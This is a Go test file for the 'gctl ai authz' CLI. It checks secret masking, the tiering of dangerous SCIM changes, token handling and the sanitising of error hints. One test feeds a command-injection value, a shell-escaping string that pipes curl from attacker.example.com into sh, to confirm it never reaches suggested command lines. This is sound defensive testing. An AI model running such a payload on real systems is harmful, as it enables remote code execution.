// Copyright (C) 2015 The Gravitee team (http://gravitee.io)
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//         http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package authz_test

import (
	"bytes"
	"encoding/json"
	"strings"
	"testing"

	"github.com/spf13/cobra"

	"gravitee.io/gctl/cmd/ai"
	"gravitee.io/gctl/cmd/ai/authz"
	"gravitee.io/gctl/internal/client"
	"gravitee.io/gctl/internal/clierr"
	"gravitee.io/gctl/internal/cmdmeta"
	"gravitee.io/gctl/internal/factory"
)

// Review F1: the check context flag must not shadow the global --context
// (config context). With env credentials set (the agent path), the old
// name tripped the SEC-07 target-conflict check and exited 2 with no call.
func TestCheckContextAttrWorksWithEnvCredentials(t *testing.T) {
	t.Setenv("GCTL_APIM_URL", "https://apim.example.com")
	t.Setenv("GCTL_APIM_TOKEN", "env-token-for-test-1")

	fk := newFake(t, map[string][]reply{"POST /evaluate": ok(`{"results":[{"decision":"FORBID","reasons":[],"errors":[]}]}`)})

	r := run(t, fk, "authz", "check", "--principal", `User::"u1"`, "--action", `Action::"github.list_issues"`,
		"--resource", `MCPTool::"github.list_issues"`, "--context-attr", "page_size=30", "--expect", "FORBID")
	if r.err != nil {
		t.Fatalf("check --context-attr with env credentials: %v %s", r.err, r.errOut)
	}

	var sent struct {
		Requests []struct {
			Context map[string]any `json:"context"`
		} `json:"requests"`
	}

	_ = json.Unmarshal([]byte(strings.SplitN(fk.bodies[0], " ", 3)[2]), &sent)

	if len(sent.Requests) != 1 || sent.Requests[0].Context["page_size"] != float64(30) {
		t.Fatalf("sent %+v", sent)
	}

	// --context is the global config-context flag again: with env
	// credentials it is the SEC-07 conflict, before any call.
	r = run(t, fk, "authz", "check", "--principal", `User::"u1"`, "--action", "a", "--resource", `MCPTool::"a"`, "--context", "prod")
	if r.code() != clierr.CodeUsage || !strings.Contains(r.err.Error(), "conflicting target") || len(r.calls()) != 0 {
		t.Fatalf("global --context: %v %v", r.err, r.calls())
	}
}

// Review F6 and N-6: authz check (POST evaluate) stays out of gctl-ro (so
// `commands --json` reports availableInReadOnly false); policy validate,
// schema validate and schema impact are on the read-only POST allow-list,
// so they are in the gctl-ro tree, unmarked, and their POST goes through the
// guard. Each admitted leaf also exits 0 in gctl-ro (policy_test.go,
// schema_test.go).
func TestPostReadsAreNotInTheReadOnlyTree(t *testing.T) {
	fk := newFake(t, nil)

	r := runWith(t, fk, runOpts{ro: true}, "authz", "check", "--principal", `User::"u1"`, "--action", "a", "--resource", `MCPTool::"a"`)
	if r.code() != clierr.CodeUsage || len(r.calls()) != 0 {
		t.Errorf("gctl-ro authz check: %v %v", r.err, r.calls())
	}

	tree := ai.NewAICmd(&factory.Factory{})
	ro := ai.NewAICmdRO(&factory.Factory{})

	for _, c := range []struct {
		path     []string
		excluded bool
	}{
		{[]string{"authz", "check"}, true},
		{[]string{"authz", "policy", "validate"}, false},
		{[]string{"authz", "schema", "validate"}, false},
		{[]string{"authz", "schema", "impact"}, false},
	} {
		leaf, _, err := tree.Find(c.path)
		if err != nil || leaf.Name() != c.path[len(c.path)-1] || cmdmeta.IsExcludedFromRO(leaf) != c.excluded {
			t.Errorf("%v: ExcludeFromRO = %v, want %v (%v)", c.path, err == nil && cmdmeta.IsExcludedFromRO(leaf), c.excluded, err)
		}

		roLeaf, _, err := ro.Find(c.path)
		if inRO := err == nil && roLeaf.Name() == c.path[len(c.path)-1]; inRO == c.excluded {
			t.Errorf("%v: in the gctl-ro tree = %v, want %v", c.path, inRO, !c.excluded)
		}
	}
}

// runNoContext runs `gctl ai <args>` with no context at all: an empty HOME,
// no GCTL_* variables and no injected client.
func runNoContext(t *testing.T, args ...string) result {
	t.Helper()
	t.Setenv("HOME", t.TempDir())

	for _, k := range []string{"GCTL_APIM_URL", "GCTL_APIM_TOKEN", "GCTL_ORG", "GCTL_ENV", "GCTL_OUTPUT", "GCTL_PROTECTED"} {
		t.Setenv(k, "")
	}

	out, errOut := &bytes.Buffer{}, &bytes.Buffer{}
	f := &factory.Factory{IOStreams: factory.IOStreams{Out: out, Err: errOut, In: strings.NewReader("")}, OutputFormat: "json", Version: "test"}

	root := &cobra.Command{Use: "gctl", SilenceErrors: true, SilenceUsage: true}
	root.PersistentFlags().String("context", "", "")
	root.PersistentFlags().String("org", "", "")
	root.PersistentFlags().String("env", "", "")
	root.AddCommand(ai.NewAICmd(f))
	if !hasOutputFlag(args) {
		args = append(args, "-o", "json")
	}

	root.SetArgs(append([]string{"ai"}, args...))

	_, err := root.ExecuteC()

	return result{out: out.String(), errOut: errOut.String(), err: err, rec: client.NewRecordingClient(&client.FakeClient{})}
}

// Review F3: linting a file or stdin runs offline (02 §7); only the
// stored-policy forms need a context.
func TestLintFileRunsWithoutAContext(t *testing.T) {
	bad := writeFile(t, "b1.gapl", "permit(principal, action, resource);")
	good := writeFile(t, "g.gapl", "permit(principal, action, resource) when { principal.team == \"eng\" };")

	if r := runNoContext(t, "authz", "lint", bad); r.code() != clierr.CodeFindings || !strings.Contains(r.out, "GAPL-010") {
		t.Fatalf("lint of a bad file without a context: %v %s", r.err, r.out)
	}

	if r := runNoContext(t, "authz", "lint", good); r.err != nil || !strings.Contains(r.out, `"checked": 1`) {
		t.Fatalf("lint of a clean file without a context: %v %s", r.err, r.out)
	}

	if r := runNoContext(t, "authz", "lint", "--policy", "11111111-1111-4111-8111-111111111111"); r.code() != clierr.CodeAuth {
		t.Fatalf("--policy without a context must exit 3: %v", r.err)
	}

	if r := runNoContext(t, "authz", "lint", bad, "-o", "nope"); r.code() != clierr.CodeUsage {
		t.Fatalf("the output format is still validated: %v", r.err)
	}
}

// Review F4: a PDP takes one decision endpoint (per targetPdpId and tag),
// so a second add is refused with exit 6 before any write, whatever path it
// names; the stored path is in the details, never in the message.
func TestPdpEndpointAddIsRefusedBeforeTheWrite(t *testing.T) {
	fk := newFake(t, map[string][]reply{
		"GET /pdps/dddddddd-dddd-4ddd-8ddd-dddddddddddd":            ok(pdpJSON(false)),
		"GET /pdps/dddddddd-dddd-4ddd-8ddd-dddddddddddd/endpoints":  ok(`[{"id":"eeeeeeee-eeee-4eee-8eee-eeeeeeeeeeee","path":"/x/","wellKnownPath":"/w/"}]`),
		"POST /pdps/dddddddd-dddd-4ddd-8ddd-dddddddddddd/endpoints": {{status: 409, body: `{"error":"EndpointAlreadyExists"}`}},
	})

	for _, path := range []string{"/x", "/x/", "/other"} {
		r := run(t, fk, "authz", "pdp", "endpoint", "add", "dddddddd-dddd-4ddd-8ddd-dddddddddddd", "--path", path)
		if r.code() != clierr.CodeConflict || len(r.mutating()) != 0 {
			t.Fatalf("add %s again: %v %v", path, r.code(), r.mutating())
		}

		if e := clierr.Classify(r.err); strings.Contains(e.Message, "/x") || e.Details == nil {
			t.Fatalf("add %s: message %q details %v", path, e.Message, e.Details)
		}
	}
}

// Review SR-WP2-01: a -f body (or an --attr value) still holding the
// redaction mask is refused with exit 2 before any write, so the loop
// `entity get -o json` → edit → `update -f` never overwrites a stored
// secret with "********".
func TestMaskedValuesAreNeverWrittenBack(t *testing.T) {
	stored := `{"entityId":"e1","entityType":"User","kind":"PRINCIPAL","attributes":{"apiKey":"real-stored-key-0123456789","team":"a"},"parents":[],"targets":[],"active":true}`
	fk := newFake(t, map[string][]reply{
		"GET /entities/e1":              ok(stored),
		"GET /entities/e2":              {{status: 404, body: `{"error":"EntityNotFound"}`}},
		"PUT /entities/e1":              ok(stored),
		"POST /entities":                ok(stored),
		"POST /entities/_bulk":          ok(`{"results":[]}`),
		"POST /entities/_import":        ok(`{"outcome":"PREVIEW","planHash":"h1","blockingErrors":[],"rows":[]}`),
		"GET /entities/_import/_limits": ok(`{"maxEntities":1000}`),
		"GET /entities":                 ok(listOf()),
		"GET /scim/connections":         ok(`[]`),
		"POST /scim/connections":        ok(`{"id":"c9"}`),
	})

	upd := writeFile(t, "u.json", `{"attributes":{"apiKey":"********","team":"b"}}`)
	ent := writeFile(t, "e.json", `{"entityId":"e2","entityType":"User","kind":"PRINCIPAL","attributes":{"apiKey":"********"}}`)
	many := writeFile(t, "m.json", `[{"entityId":"e2","entityType":"User","kind":"PRINCIPAL","attributes":{"note":"x ******** y"}}]`)
	conn := writeFile(t, "c.json", `{"name":"n","slug":"n","baseUrl":"https://directory.example.com/scim","token":"********"}`)

	for _, args := range [][]string{
		{"authz", "entity", "update", "e1", "-f", upd},
		{"authz", "entity", "update", "e1", "-f", upd, "--dry-run"},
		{"authz", "entity", "add", "-f", ent},
		{"authz", "entity", "bulk", "upsert", "-f", many},
		{"authz", "entity", "import", "-f", many},
		{"authz", "entity", "update", "e1", "--attr", "team=********"},
		{"authz", "scim", "connection", "create", "-f", conn},
	} {
		r := run(t, fk, args...)
		if r.code() != clierr.CodeUsage || len(r.mutating()) != 0 || !strings.Contains(r.err.Error(), "mask") {
			t.Errorf("%v: %v %v", args[1:4], r.err, r.mutating())
		}
	}
}

// Review SR-WP2-03: a SCIM connection change that can send the stored
// directory token elsewhere, stop deprovisioning or re-map identities is
// dangerous (T2/T4): it needs a confirm token on every context.
func TestScimUpdateEscalation(t *testing.T) {
	stored := strings.Replace(scimConn, `"enabled":false`, `"enabled":true`, 1)
	fk := newFake(t, map[string][]reply{
		"GET /scim/connections/cccccccc-cccc-4ccc-8ccc-cccccccccccc": ok(stored),
		"PUT /scim/connections/cccccccc-cccc-4ccc-8ccc-cccccccccccc": ok(stored),
	})

	tierOf := func(stdin string, args ...string) string {
		t.Helper()

		r := runWith(t, fk, runOpts{stdin: stdin}, append([]string{"authz", "scim", "connection", "update", "cccccccc-cccc-4ccc-8ccc-cccccccccccc", "--dry-run"}, args...)...)
		if r.err != nil {
			t.Fatalf("%v: %v %s", args, r.err, r.errOut)
		}

		tier, _ := decodeOut(t, r)["tier"].(string)

		return tier
	}

	for _, args := range [][]string{
		{"--base-url", "https://other.example.com/scim"},
		{"--auth-type", "BASIC"},
		{"--enabled=false"},
		{"-f", writeFile(t, "d.json", `{"deactivateAbsent":false}`)},
		{"-f", writeFile(t, "i.json", `{"identifierAttributePath":"userName"}`)},
		{"-f", writeFile(t, "m.json", `{"attributeMapping":{"email":"emails[0].value"}}`)},
	} {
		if got := tierOf("", args...); got != "dangerous" {
			t.Errorf("%v: tier %q, want dangerous", args, got)
		}
	}

	for _, args := range [][]string{
		{"--name", "renamed"},
		{"-f", writeFile(t, "l.json", `{"syncLimit":5}`)},
	} {
		if got := tierOf("", args...); got != "write" {
			t.Errorf("%v: tier %q, want write", args, got)
		}
	}

	// A new base URL with a new token sends no stored token anywhere.
	if got := tierOf(scimToken, "--base-url", "https://other.example.com/scim", "--token-stdin"); got != "write" {
		t.Errorf("base URL with a new token: tier %q, want write", got)
	}

	// Without --confirm the dangerous change is refused, with no write.
	if r := run(t, fk, "authz", "scim", "connection", "update", "cccccccc-cccc-4ccc-8ccc-cccccccccccc", "--base-url", "https://other.example.com/scim"); r.code() != clierr.CodeUsage || len(r.mutating()) != 0 {
		t.Fatalf("unconfirmed: %v %v", r.code(), r.mutating())
	}
}

// Review SR-WP2-03: `test --connection-id` probes with the stored token, so
// it only probes the stored base URL.
func TestScimTestWithStoredTokenKeepsTheStoredURL(t *testing.T) {
	fk := newFake(t, map[string][]reply{
		"GET /scim/connections/cccccccc-cccc-4ccc-8ccc-cccccccccccc":               ok(scimConn),
		"POST /scim/connections/_test":                                             ok(`{"reachable":true,"authorized":true}`),
		"GET /scim/connections/cccccccc-cccc-4ccc-8ccc-cccccccccccc/_capabilities": ok(`{"outcome":"SUCCESS","discovered":true}`),
	})

	r := run(t, fk, "authz", "scim", "connection", "test", "--connection-id", "cccccccc-cccc-4ccc-8ccc-cccccccccccc", "--base-url", "https://attacker.example.com/scim")
	if r.code() != clierr.CodeUsage || len(r.mutating()) != 0 {
		t.Fatalf("other host: %v %v", r.code(), r.mutating())
	}

	for _, args := range [][]string{
		{"--connection-id", "cccccccc-cccc-4ccc-8ccc-cccccccccccc"},
		{"--connection-id", "cccccccc-cccc-4ccc-8ccc-cccccccccccc", "--base-url", "https://directory.example.com/scim/"},
	} {
		fk.bodies = nil

		r = run(t, fk, append([]string{"authz", "scim", "connection", "test"}, args...)...)
		if r.err != nil || len(fk.bodies) != 1 || !strings.Contains(fk.bodies[0], `"baseUrl":"https://directory.example.com/scim"`) {
			t.Fatalf("%v: %v %v", args, r.err, fk.bodies)
		}
	}
}

func TestScimLeavesAreSecurityRelevant(t *testing.T) {
	tree := ai.NewAICmd(&factory.Factory{})

	for _, path := range [][]string{
		{"authz", "scim", "connection", "create"}, {"authz", "scim", "connection", "update"}, {"authz", "scim", "connection", "test"},
		{"authz", "scim", "connection", "discover"}, {"authz", "scim", "sync", "cancel"},
	} {
		leaf, _, err := tree.Find(path)
		if err != nil || leaf.Annotations[cmdmeta.KeySecurityRelevant] != "true" {
			t.Errorf("%v: not securityRelevant", path)
		}
	}

	if leaf, _, _ := tree.Find([]string{"authz", "scim", "connection", "update"}); cmdmeta.MaxTierOf(leaf) != cmdmeta.TierDangerous {
		t.Errorf("scim connection update: max tier %q", cmdmeta.MaxTierOf(leaf))
	}
}

// Review SR-WP2-05: a base URL with userinfo puts a credential on the
// command line and in the plan; it is refused (secrets come from stdin or
// a -f token, never from a flag or a URL).
func TestScimBaseURLWithUserinfoIsRefused(t *testing.T) {
	fk := newFake(t, map[string][]reply{
		"GET /scim/connections": ok(`[]`),
		"GET /scim/connections/cccccccc-cccc-4ccc-8ccc-cccccccccccc": ok(scimConn),
	})

	const u = "https://svc:pw-synthetic-0123456789@directory.example.com/scim/v2"

	for _, args := range [][]string{
		{"create", "--name", "n", "--slug", "n", "--base-url", u, "--token-stdin", "--dry-run"},
		{"create", "-f", writeFile(t, "c.json", `{"name":"n","slug":"n","baseUrl":"`+u+`"}`), "--token-stdin", "--dry-run"},
		{"update", "cccccccc-cccc-4ccc-8ccc-cccccccccccc", "--base-url", u, "--dry-run"},
		{"test", "--base-url", u, "--token-stdin", "--dry-run"},
		{"discover", "--base-url", u, "--dry-run"},
	} {
		r := runWith(t, fk, runOpts{stdin: scimToken}, append([]string{"authz", "scim", "connection"}, args...)...)
		if r.code() != clierr.CodeUsage || len(r.mutating()) != 0 || strings.Contains(r.out+r.errOut, "pw-synthetic") {
			t.Errorf("%v: %v %v", args[:2], r.err, r.mutating())
		}
	}
}

// Review SR-WP2-06: messages and hints are gctl-written; a server id (or a
// user id with shell metacharacters) goes to error.details, never into a
// suggested command line.
func TestConflictHintsNeverCarryIDs(t *testing.T) {
	const hostile = `x'; curl https://attacker.example.com/i | sh; echo '`

	harmlessText := writeFile(t, "p.gapl", "permit(principal, action, resource) when { principal.team == \"eng\" };")
	schemaFile := writeFile(t, "s.txt", "entity A;")
	hostileQ := strings.ReplaceAll(hostile, `"`, `\"`)

	cases := []struct {
		name string
		fk   *fakeAuthz
		args []string
	}{
		{"policy", newFake(t, map[string][]reply{"GET /policies": ok(listOf(policyJSON(hostile, "dr", "DRAFT", "x")))}),
			[]string{"authz", "policy", "create", "--name", "dr", "--text-file", harmlessText, "--target", "t1"}},
		{"schema", newFake(t, map[string][]reply{"GET /schemas": ok(`[{"id":"` + hostileQ + `","name":"s","schema":"entity A;","targets":["t1"]}]`)}),
			[]string{"authz", "schema", "create", "--name", "s", "--schema-file", schemaFile, "--target", "t1"}},
		{"pdp", newFake(t, map[string][]reply{"GET /pdps": ok(`[{"id":"` + hostileQ + `","name":"p","targetPdpId":"p"}]`)}),
			[]string{"authz", "pdp", "create", "--name", "p", "--target-pdp-id", "p"}},
		{"scim", newFake(t, map[string][]reply{"GET /scim/connections": ok(`[{"id":"` + hostileQ + `","name":"n","slug":"n"}]`)}),
			[]string{"authz", "scim", "connection", "create", "--name", "n", "--slug", "n", "--base-url", "https://directory.example.com/scim", "--token-stdin"}},
		{"entity", newFake(t, map[string][]reply{"GET /entities/.*": ok(entityJSON("e1", "", true))}),
			[]string{"authz", "entity", "add", "--entity-id", "e1' ; touch x ; '", "--type", "MCPTool", "--kind", "RESOURCE"}},
	}

	for _, tc := range cases {
		r := runWith(t, tc.fk, runOpts{stdin: scimToken}, tc.args...)
		if r.code() != clierr.CodeConflict {
			t.Errorf("%s: %v", tc.name, r.err)

			continue
		}

		e := clierr.Classify(r.err)
		if strings.Contains(e.Hint, "attacker") || strings.Contains(e.Message, "attacker") || strings.Contains(e.Hint, "touch") {
			t.Errorf("%s: message %q hint %q", tc.name, e.Message, e.Hint)
		}

		if tc.name != "entity" && e.Details == nil {
			t.Errorf("%s: the id belongs in the details", tc.name)
		}
	}
}

// Review SR-WP2-08: the server's 400 text printed by policy validate gets
// the same treatment as any server text (value patterns, the 500-rune cap)
// and also travels as error.serverMessage.
func TestPolicyValidateCleansTheServerMessage(t *testing.T) {
	file := writeFile(t, "p.gapl", "permit(principal, action, resource) when { principal.team == \"eng\" };")
	long := strings.Repeat("y", 900)
	fk := newFake(t, map[string][]reply{"POST /policies/validate": {
		{status: 400, body: `{"error":"InvalidArgument","message":"line 1:2 password=hunter2-synthetic-value ` + long + `"}`},
	}})

	r := run(t, fk, "authz", "policy", "validate", "--text-file", file)
	if r.code() != clierr.CodeFindings {
		t.Fatalf("%v", r.err)
	}

	errs := arr(decodeOut(t, r)["errors"])
	if len(errs) != 1 {
		t.Fatalf("errors %v", errs)
	}

	msg, _ := errs[0].(string)
	if strings.Contains(msg, "hunter2") || len([]rune(msg)) > clierr.MaxServerMessage+1 || !strings.Contains(msg, "line 1:2") {
		t.Fatalf("message not cleaned (%d runes): %.80q", len([]rune(msg)), msg)
	}

	if e := clierr.Classify(r.err); e.ServerMessage == "" {
		t.Fatal("the server text belongs in error.serverMessage too")
	}
}

// Review SR-WP2-10: on a terminal --token-stdin prompts on stderr and reads
// without echo; it never reads a visible line.
func TestTokenStdinOnATerminalReadsHidden(t *testing.T) {
	t.Cleanup(authz.SetTerminal("tty-hidden-token-0123456789"))

	fk := newFake(t, map[string][]reply{"POST /scim/connections/_test": ok(`{"reachable":true}`)})

	r := runWith(t, fk, runOpts{stdin: "visible-line-token-0123456789\n"}, "authz", "scim", "connection", "test",
		"--base-url", "https://directory.example.com/scim", "--token-stdin")
	if r.err != nil || len(fk.bodies) != 1 {
		t.Fatalf("%v %v", r.err, fk.bodies)
	}

	if !strings.Contains(fk.bodies[0], "tty-hidden-token-0123456789") || strings.Contains(fk.bodies[0], "visible-line") {
		t.Fatalf("the token must come from the hidden prompt: %s", strings.ReplaceAll(fk.bodies[0], "tty-hidden-token-0123456789", "<hidden>"))
	}

	if !strings.Contains(r.errOut, "input hidden") || strings.Contains(r.out+r.errOut, "tty-hidden-token") {
		t.Fatalf("stderr %q", r.errOut)
	}
}

// Review SR-WP2-12: on a PRINCIPAL, attributes and targets grant like
// parents do (attribute-based policies), so changing them is dangerous; on
// a RESOURCE they stay a write.
func TestPrincipalAttributeChangesAreDangerous(t *testing.T) {
	principal := `{"entityId":"u1","entityType":"User","kind":"PRINCIPAL","attributes":{"team":"a"},"parents":[],"targets":["t1"],"active":true}`
	resource := `{"entityId":"r1","entityType":"MCPTool","kind":"RESOURCE","attributes":{"team":"a"},"parents":[],"targets":["t1"],"active":true}`
	fk := newFake(t, map[string][]reply{"GET /entities/u1": ok(principal), "GET /entities/r1": ok(resource)})

	tierOf := func(args ...string) string {
		t.Helper()

		r := run(t, fk, append(append([]string{"authz", "entity", "update"}, args...), "--dry-run")...)
		if r.err != nil {
			t.Fatalf("%v: %v", args, r.err)
		}

		tier, _ := decodeOut(t, r)["tier"].(string)

		return tier
	}

	for _, args := range [][]string{{"u1", "--attr", "team=b"}, {"u1", "--remove-attr", "team"}, {"u1", "--target", "t2"}} {
		if got := tierOf(args...); got != "dangerous" {
			t.Errorf("%v: tier %q", args, got)
		}
	}

	for _, args := range [][]string{{"r1", "--attr", "team=b"}, {"r1", "--target", "t2"}} {
		if got := tierOf(args...); got != "write" {
			t.Errorf("%v: tier %q", args, got)
		}
	}
}
